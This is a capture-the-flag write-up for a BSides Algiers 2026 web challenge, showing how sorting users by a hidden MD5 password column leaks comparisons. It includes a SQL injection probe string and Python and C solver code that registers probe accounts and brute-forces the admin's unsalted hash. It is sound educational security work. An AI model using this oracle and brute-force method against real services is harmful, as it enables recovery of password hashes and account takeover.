---
title: "\"Bsides 2k26\": Turning ORDER BY Into an MD5 Oracle"
date: 2026-12-23T15:00:00+01:00
tags: ["ctf", "write-up", "bsides", "web", "crypto", "md5"]
image: ../images/libraryvault-v2.jpg
author: "hxuu"
description: "A sorted user list, a hidden password hash column, and 10^9 MD5 candidates. How our team leaked admin's password hash one comparison at a time, and how I re-solved it without sorting a billion hashes."
---

"This is such a crypto chall disguised as a web one."

MadRat sent that at 4:07 PM, went quiet for a bit, then came back at 5:42 PM with the flag. In between, we spent the afternoon turning a sorted user list into an MD5 oracle.

This is a different challenge from the [Library Vault I wrote about for BSides 2025](/blog/bsides25/library-vault). No CDN, no admin bot, no XSS. Just Flask, SQLite, and a billion possible passwords.

## TL;DR

* `/api/catalog?table=users&sort=passwordhash` sorts users by their hidden MD5 password hash, then returns only usernames. The ordering still leaks comparisons between admin's hash and any user we register.
* Admin's password is `EMP-` followed by 9 digits, stored as unsalted MD5. That's 10^9 candidates.
* During the CTF, we computed all 10^9 candidate hashes, sorted them (partial keys + radix sort), and binary searched the list with around 30 catalog queries.
* Later I re-solved it without the billion-entry sort: binary search the first 24 bits of admin's MD5 using on-demand probe passwords, scan the 10^9 `EMP-` space once, then identify the exact password among around 226 candidates. About 80 seconds and ~280 HTTP requests total.

## Challenge overview

* CTF: BSides Algiers 2026
* Challenge: LibraryVault
* Category: Web
* Attachment: [`LibraryVault.zip`]()

The app is small. A Flask server with SQLite behind it, `/join`, `/login`, and an `/api/catalog` endpoint that powers the books UI. The flag lives behind `/admin`:

```python
@admin_bp.route("/admin")
@admin_required
def admin_panel():
    conn = get_db()
    ...
    with open(current_app.config["FLAG_PATH"]) as f:
        flag = f.read().strip()
    return render_template("admin.html", ..., flag=flag)
```

And `admin_required` only checks the session:

```python
if session.get("username") != "admin":
    flash("Admin access required.", "error")
    return redirect(url_for("auth.login_page"))
```

So the goal is clear: log in as `admin`. The admin row is generated in `setup_db.py`:

```python
conn.executemany("INSERT INTO users (username, passwordhash) VALUES (?,?)", [
    ("admin", hashlib.md5(f"EMP-{secrets.randbelow(10**9):09d}".encode()).hexdigest()),
])
```

That gives us the format and the keyspace: `EMP-XXXXXXXXX`, 9 digits, 10^9 possibilities, unsalted MD5, stored as a hex string.

## The SQLi that looks real

The catalog endpoint passes user input into a query:

```python
rows = conn.execute(
    f"SELECT * FROM {table} {clause} ORDER BY {sort} ASC", params
).fetchall()
```

An f-string next to `conn.execute` is usually where the fun starts, so we tried the obvious thing. With `search=%'or1=1--%`, `year_from=1000`, `year_to=2000`, the server logs showed:

```text
[+] Params: ["%'or1=1--%", "%'or1=1--%", 1000, 2000]
SELECT * FROM books WHERE (title LIKE ? OR author LIKE ?) AND year >= ? AND year <= ? ORDER BY title ASC
```

Every value from `search`, `year_from`, and `year_to` goes through `?` bindings, so that part is safe. The f-string only interpolates `table`, `clause`, and `sort`, and the first two are constrained:

```python
_IDENT = re.compile(r'^[a-zA-Z]+$')

if not _IDENT.match(table) or not _IDENT.match(sort):
    return jsonify({"error": "invalid parameters"}), 400

if not table_exists(conn, table):
    return jsonify({"error": "not found"}), 404

if sort not in table_columns(conn, table):
    return jsonify({"error": "invalid sort"}), 400
```

`table` has to exist and match `^[a-zA-Z]+$`. `sort` has to be a real column name made of letters. No punctuation, no expressions, no SQLi.

There was one more thing worth noticing. A first probe with `GET /api/catalog?table=users&search=admin&sort=username&year_from=1&year_to=1` showed that the query reads full rows, including `passwordhash`, but `catalog_query` filters the response with `apimeta`:

```python
conn.executemany("INSERT INTO apimeta VALUES (?,?)", [
    ("books",   "id,title,author,year"),
    ("users",   "id,username"),
    ("apimeta", "tablename"),
])
```

After fetching the rows, it only keeps keys listed in `exposecols`. So `table=users` returns `id` and `username`, never `passwordhash`.

Good. No injection and no column leak. Except `sort=passwordhash` passes the column check.

## Sorting what you cannot read

Here's the request that reframed the whole challenge:

```http
GET /api/catalog?table=users&sort=passwordhash
```

`passwordhash` matches `^[a-zA-Z]+$` and it is a column of `users`, so the endpoint happily runs:

```sql
SELECT * FROM users ORDER BY passwordhash ASC
```

Then it strips `passwordhash` from the response and returns a list of usernames in hash order. SQLite compares TEXT with binary collation, so the lowercase hex MD5 strings sort lexicographically, which is the same as sorting the raw digest bytes. We can't read admin's hash, but we can see where it sits relative to everyone else's.

Registration is unrestricted apart from the password policy:

```python
@api_bp.route("/register", methods=["POST"])
def register():
    data = request.get_json(silent=True) or {}
    username = str(data.get("username", "")).strip()
    password = str(data.get("password", "")).strip()
    ...
    if not valid_password(password):
        return jsonify({"error": "password must be ≥8 chars with uppercase and digit"}), 400

    conn = get_db()
    ok = insert_user(conn, username, hashlib.md5(password.encode()).hexdigest())
```

There's no rate limiter on `/api/register` or `/api/catalog`. The only limiter in the app is on `/login`:

```python
if not allow(request.remote_addr, 5.0):
    flash("Too many attempts. Please wait a moment.", "error")
```

If things aren't clear yet. We need an oracle; a question that is answered with yes/no that reveals information about the admin hash.

Here it is:

1. Register user `probe` with a password `P` we choose. Its stored hash is `MD5(P)`.
2. Request `/api/catalog?table=users&sort=passwordhash`.
3. If `admin` appears before `probe`, admin's hash is smaller than `MD5(P)`. If `probe` appears before `admin`, admin's hash is larger.

Two usernames in a sorted list give us one comparison. That's the whole web bug. Everything after this is search strategy.

Let's see how we weaponized this.

## The billion-hash binary search

MadRat's first version was nibble by nibble (a nibble is 4bits): register a batch of users whose hashes start with each hex digit `0` through `f`, see where admin lands, and repeat for the next digit. The problem is that we don't get to pick a password's MD5 prefix for free, and random probe users don't land where we need them.

The better version uses the thing we already know: the entire candidate set. Admin's password is one of `EMP-000000000` through `EMP-999999999`. We know all 10^9 passwords, so we can compute all 10^9 hashes. Sort them, pick the middle one, register its password as a user, and compare admin's position against it. If admin sorts before the middle, the answer is in the left half. Otherwise it's in the right half. That's standard binary search over the sorted candidate hashes, around 30 comparisons instead of 10^9 login attempts.

The web part is tiny: 30 registrations and 30 catalog requests. The cost is preparing the sorted list so you can pick the median at each step.

I started generating the hashes with a bash loop and quickly realized it was going to take forever. My teammate was generous to sponsor us with a VPS and asked if 64GB of RAM was enough. I guessed 6GB max. MadRat actually wrote the thing: compute all 10^9 `EMP-` hashes, keep only partial hash data to save memory, radix sort the whole set, then run the binary search against the live catalog. By 5:42 PM the flag was out :)

That solve was solid, but it bothered me that we needed a big box and a radix sort just to pick 30 probes.

## Doing it without the billion-entry sort

A few days later I re-solved the challenge to see how small we could make the preprocessing. The binary search doesn't need a sorted list of all candidates if we can generate a probe for a chosen hash prefix on demand.

The key observation: comparing two hex MD5 strings is the same as comparing their high bits first. If a probe's MD5 starts with the 6 hex digits `p`, then that probe splits the hash space at `p`. If admin's hash sorts before the probe, admin's first 24 bits are at most `p`. If admin sorts after, they are at least `p`.

Probe passwords don't have to be `EMP-` passwords. Registration accepts any password with ≥8 chars, an uppercase letter, and a digit. So for any prefix we want, we can brute force a probe password like `Aa100000001`, `Aa100000002`, and so on until its MD5 starts with that prefix. For a 6-hex-char prefix (24 bits), that's about `16^6 = 16,777,216` MD5 computations on average. Trivial in C with OpenMP (OpenMP is a parallel programming API btw).

A tiny C helper does both jobs (OpenSSL MD5 + OpenMP, trimmed down here):

```c
// find: brute force a password starting with "Aa1" whose MD5 starts with a 6-hex prefix
#pragma omp parallel for schedule(static)
for (long i = base; i < base + CHUNK; i++) {
    if (found) continue;
    char buf[64], hex[33];
    unsigned char dig[16];
    int n = snprintf(buf, sizeof(buf), "Aa1%08ld", i);
    MD5((unsigned char *)buf, n, dig);
    if (!match_prefix(dig, prefix))
        continue;
    // save buf and dig, stop the search
}

// emp: scan all 10^9 admin candidates and print matches for a set of prefixes
#pragma omp parallel for schedule(static)
for (long i = 0; i < 1000000000L; i++) {
    char buf[64], hex[33];
    unsigned char dig[16];
    int n = snprintf(buf, sizeof(buf), "EMP-%09ld", i);
    MD5((unsigned char *)buf, n, dig);
    if (match_prefix(dig, prefix)) {
        // print buf and hex
    }
}
```

Both modes compare the first 3 bytes of the digest, which is the first 6 hex characters. That's enough to run a 24-bit binary search:

```python
lo, hi = 0, 0x1000000
for step in range(24):
    if hi - lo <= 1:
        break
    mid = (lo + hi) // 2

    # C helper: find a valid password whose MD5 starts with f"{mid:06x}"
    pw = find_probe(f"{mid:06x}")
    name = f"p{step}"
    register(name, pw)

    names = catalog("users", "passwordhash")
    if names.index("admin") < names.index(name):
        hi = mid          # admin hash < probe hash
    else:
        lo = mid          # admin hash > probe hash
```

After 24 iterations we know admin's first 24 bits (the 6 hex characters) up to the last split, so I kept a window of adjacent prefixes to cover equality at the boundary.

Now use the second helper mode: scan `EMP-000000000` through `EMP-999999999` once and collect every password whose MD5 falls in that prefix window. In my local run the window was around `a66e45` (I included `a66e44` through `a66e47`), and the scan returned 226 candidates out of 10^9.

The final step is the same oracle trick, batched. Sort those 226 candidates by their full MD5 hex, register each one as a user, then fetch the sorted catalog one more time. Admin's position among those 226 usernames tells us exactly which candidate's hash it shares. Since the true password is in the candidate set, that's the password.

```python
cands = sorted(emp_candidates, key=lambda row: row[1])  # (password, md5hex)
for i, (pw, _) in enumerate(cands):
    register(f"c{i}", pw)

names = catalog("users", "passwordhash")
admin_pos = names.index("admin")
k = sum(names.index(f"c{i}") < admin_pos for i in range(len(cands)))
# cands[k] or cands[k - 1] depending on tie order, verify with /login
```

In my local run the recovered password was `EMP-896917943`, whose MD5 is `a66e45b7f262dbc81bf2f47bcb49ace6`. I logged in as admin, opened `/admin`, and read the flag. The local docker build serves a test placeholder, `shellmates{f4k3_fl4g_f0r_t3st1ng}`, so don't go submitting that one ;)

Numbers from the simplified solve:

* 24 binary-search probes (48 HTTP requests)
* 226 candidate registrations plus 1 catalog read and 1 login
* around 280 HTTP requests total
* around 1.4B local MD5 computations (roughly 400M for the probes, 1B for the `EMP-` scan)
* about 80 seconds on 8 cores
* no multi-gigabyte hash arrays and no radix sort

## Lessons learned

* **A sort is an oracle.** Hiding a column from JSON doesn't hide its ordering. Any endpoint that lets you `ORDER BY` an unexposed column turns into a comparison primitive.
* **Missing rate limits matter where the oracle is.** Login was limited to one attempt every 5 seconds. Register and catalog had no limiter at all, so the search happened there and login was only the final verification.
* **You rarely need to materialize the whole sorted set.** Sorting 10^9 hashes was one way to pick medians, but generating a probe for the current 24-bit prefix on demand was enough, with far less memory.
* **Separate the web bug from the search.** The web part gave us one comparison per request. The crypto part told us where to point each comparison. Neither half is enough on its own.
* **My teammate was right about the genre.** It was a cryptography challenge wearing a Flask app, but the web side was still doing the heavy lifting.

## References

1. [What is Hashing? Hashing Algorithm, Hash Collisions & Hash Functions](https://www.youtube.com/watch?v=pMM9cIAFAug), the video MadRat dropped in chat while explaining the binary search.
